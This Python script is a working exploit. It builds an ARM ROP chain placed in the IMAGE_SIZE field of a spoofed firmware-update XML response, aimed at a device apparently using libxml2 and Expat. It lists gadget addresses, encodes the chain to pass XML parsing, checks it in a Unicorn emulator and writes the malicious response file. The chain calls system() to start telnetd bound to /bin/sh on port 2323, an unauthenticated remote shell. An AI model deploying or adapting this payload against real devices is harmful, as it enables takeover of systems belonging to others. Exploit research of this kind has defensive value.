#!/usr/bin/env python3
"""A-build ROP chain -> system("/usr/sbin/telnetd -l /bin/sh -p 2323 -F").

Verified geometry: IMAGE_SIZE -> r7+0x10; epilogue 0x86c78e
  mov sp,r7 ; add sp,#0x2c ; pop {r4,r7,pc}  => PC at payload offset 36.

Every payload word is a valid XML UTF-8 sequence with NO & < > so Expat
delivers IMAGE_SIZE in a single character-data callback (no entity splits).

Primitives (all UTF-8-valid, no XML specials):
  POP5   0x4091d448  pop {r3,r4,r5,r6,r7,pc}
  STORE  0x4092c764  str r6,[r5] ; pop {r3,r4,r5,r6,r7,pc}
  ZERO   0x4098c624  mov r3,#0 ; str r4,[r0] ; stmib r0,{r3,r5} ; str r3,[r0,#12] ;
                     str r3,[r0,#16] ; str r3,[r0,#20] ; pop {r4,r5,r6,r7,r8,pc}
  MOVR0  0x4092bce0  mov r0,r5 ; pop {r3,r4,r5,r6,r7,pc}
  LDRR0  0x4092c948  ldr r0,[sp,#4] ; add sp,sp,#12 ; pop {pc}
  ADDER  0x404aa0cc  add r3,r4,r3 ; add r4,r4,r2 ; str r5,[r0] ; stmib r0,{r3,r4} ; pop {r4,r5,r6,pc}
  BLX    0x409ecc7c  blx r3 ; pop {r3,pc}
system 0x40933214 = 0x20207235 + 0x2072bfdf
"""
import struct, sys, os

BASE    = 0x408fe000
POP5    = BASE + 0x1f448
STORE   = BASE + 0x2e764
ZERO    = 0x4098c624
MOVR0   = BASE + 0x2dce0
LDRR0   = BASE + 0x2e948
BLX     = BASE + 0xEEC7C
ADDER   = 0x404aa0cc
SYS_LO  = 0x20207235
SYS_HI  = 0x2072bfdf
SYSTEM  = (SYS_LO + SYS_HI) & 0xffffffff
SCRATCH = 0x40a2c230
CMD     = 0x40a2c450          # 0x50..0x74: valid UTF-8, no & < >
COMMAND = '/usr/sbin/telnetd -l /bin/sh -p 2323 -F'
COMMAND = COMMAND + ' ' * (40 - len(COMMAND))
assert len(COMMAND) == 40, len(COMMAND)
assert SYSTEM == 0x40933214
FILL = 0x41414141

w = [struct.unpack('<I', COMMAND[i:i+4].encode())[0] for i in range(0, 40, 4)]
words = [POP5]
# POP5 -> mov r0,r5 (r0 = CMD+36), frame: r3,r4,r5,r6,r7,pc
words += [FILL, FILL, CMD + 36, FILL, FILL, MOVR0]
# MOVR0 sets r0 = CMD+36, pops {r3,r4,r5,r6,r7,pc} -> ZERO
words += [FILL, FILL, FILL, FILL, FILL, ZERO]
# ZERO writes 0 at CMD+40 (and junk beyond), pops {r4,r5,r6,r7,r8,pc}
# r5=CMD, r6=w0 -> STORE writes the first command word
words += [FILL, CMD, w[0], FILL, FILL, STORE]
# remaining 9 words, each fed by the previous STORE pop
for i in range(1, 10):
    words += [FILL, FILL, CMD + 4*i, w[i], FILL, STORE]
# set r0 = SCRATCH for the adder
words += [FILL, FILL, SCRATCH, FILL, FILL, MOVR0]
# adder: r3 = r4 + r3 = system
words += [SYS_HI, SYS_LO, FILL, FILL, FILL, ADDER]
# ldr r0,[sp,#4] = CMD ; pc = BLX
words += [FILL, FILL, FILL, LDRR0]
words += [FILL, CMD, FILL, BLX]
# after system returns (it should not): crash
words += [FILL, 0x41414141]

payload = b'A'*36 + b''.join(struct.pack('<I', x) for x in words)

def utf8_text(b):
    s = b.decode('utf-8')
    for ch in s:
        o = ord(ch)
        assert not (o < 0x20 and o not in (9,10,13)), hex(o)
        assert not (0x80 <= o <= 0x9f), hex(o)
        assert o not in (0xfffe,0xffff)
    return s

def report():
    print('words', len(words), 'payload', len(payload))
    print('specials & < >:', payload.count(b'&'), payload.count(b'<'), payload.count(b'>'))
    print('utf8 ok:', repr(utf8_text(payload)))
    for name, v in [('POP5',POP5),('STORE',STORE),('ZERO',ZERO),('MOVR0',MOVR0),
                    ('LDRR0',LDRR0),('BLX',BLX),('ADDER',ADDER),
                    ('SCRATCH',SCRATCH),('CMD',CMD)]:
        assert utf8_text(v.to_bytes(4,'little')) is not None
        print(f'  {name:7s} {v:08x}')

def unicorn():
    from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UcError, UC_HOOK_CODE
    from unicorn.arm_const import (UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                                   UC_ARM_REG_R3, UC_ARM_REG_R4, UC_ARM_REG_R5,
                                   UC_ARM_REG_R6, UC_ARM_REG_R7, UC_ARM_REG_SP,
                                   UC_ARM_REG_PC)
    from elftools.elf.elffile import ELFFile
    LIBC=os.environ.get('LIBC','./libc-2.12.2.so')
    XML2=os.environ.get('XML2','./extraido-A/usr/lib/libxml2.so.2.7.6')
    uc = Uc(UC_ARCH_ARM, UC_MODE_ARM)
    uc.mem_map(0x40000000, 0x1400000)
    for path, base in ((LIBC, BASE), (XML2, 0x4045d000)):
        with open(path,'rb') as f:
            elf = ELFFile(f)
            for seg in elf.iter_segments():
                if seg['p_type']=='PT_LOAD':
                    uc.mem_write(base+seg['p_vaddr'], seg.data())
    uc.mem_write(SCRATCH, b'\x00'*0x100)
    uc.mem_write(CMD, b'\x00'*0x100)
    STACK = 0xbe000000
    uc.mem_map(STACK, 0x20000)
    BUF = STACK + 0x8000
    r7frame = BUF - 0x10
    uc.mem_write(BUF, payload)
    for r in range(13): uc.reg_write(r, 0)
    uc.reg_write(UC_ARM_REG_R7, r7frame)
    uc.reg_write(UC_ARM_REG_SP, r7frame + 0x2c)
    r4 = int.from_bytes(uc.mem_read(r7frame+0x2c,4),'little')
    r7 = int.from_bytes(uc.mem_read(r7frame+0x30,4),'little')
    pc = int.from_bytes(uc.mem_read(r7frame+0x34,4),'little')
    assert pc == POP5
    uc.reg_write(UC_ARM_REG_R4, r4); uc.reg_write(UC_ARM_REG_R7, r7)
    uc.reg_write(UC_ARM_REG_R5, 0); uc.reg_write(UC_ARM_REG_R6, 0)
    uc.reg_write(UC_ARM_REG_SP, r7frame + 0x38); uc.reg_write(UC_ARM_REG_PC, pc)
    hit=[]
    def hook(uc, addr, size, user):
        if addr == SYSTEM:
            r0 = uc.reg_read(UC_ARM_REG_R0)
            mem = bytes(uc.mem_read(r0, 44))
            hit.append((r0, mem))
            print('HIT system r0=%08x r3=%08x' % (r0, uc.reg_read(UC_ARM_REG_R3)))
            print('cmd=', repr(mem))
            uc.emu_stop()
    uc.hook_add(UC_HOOK_CODE, hook)
    try:
        uc.emu_start(pc, 0, count=30000)
    except UcError as e:
        print('ERR', e, 'pc=%08x' % uc.reg_read(UC_ARM_REG_PC))
    assert hit, 'system not reached'
    r0, mem = hit[-1]
    assert r0 == CMD
    assert mem[:40].decode() == COMMAND and mem[40] == 0
    print('UNICORN OK: system(%r) with r3=%08x' % (COMMAND, SYSTEM))

def write_response(path=None):
    import base64
    text = payload.decode('utf-8')      # no XML specials, no escaping needed
    assert '&' not in text and '<' not in text and '>' not in text
    xml = ('<?xml version="1.0" encoding="utf-8"?>'
           '<RESPONSE><REQ_ID>00000000031542094285</REQ_ID>'
           '<RESULT_CD>900</RESULT_CD><MSG>u</MSG>'
           '<IMAGE_URL>http://192.0.2.10:18081/fw.ROM</IMAGE_URL>'
           '<UPDATE_CNT>1</UPDATE_CNT>'
           f'<IMAGE_SIZE>{text}</IMAGE_SIZE>'
           '<IMAGE_DIR>x</IMAGE_DIR><IMAGE_NAME>x</IMAGE_NAME>'
           '<IMAGE_REV>1</IMAGE_REV><IMAGE_VER>1</IMAGE_VER>'
           '<CDN_URL>http://192.0.2.10:18081/</CDN_URL></RESPONSE>').encode('utf-8')
    if path is None:
        path=os.path.join(os.path.dirname(os.path.abspath(__file__)),'rop_stack_response.xml')
    open(path,'wb').write(xml)
    open(path+'.b64','wb').write(base64.b64encode(xml))
    print('written', path, len(xml))

if __name__=='__main__':
    report()
    if '--unicorn' in sys.argv:
        unicorn()
    if '--write' in sys.argv:
        write_response()
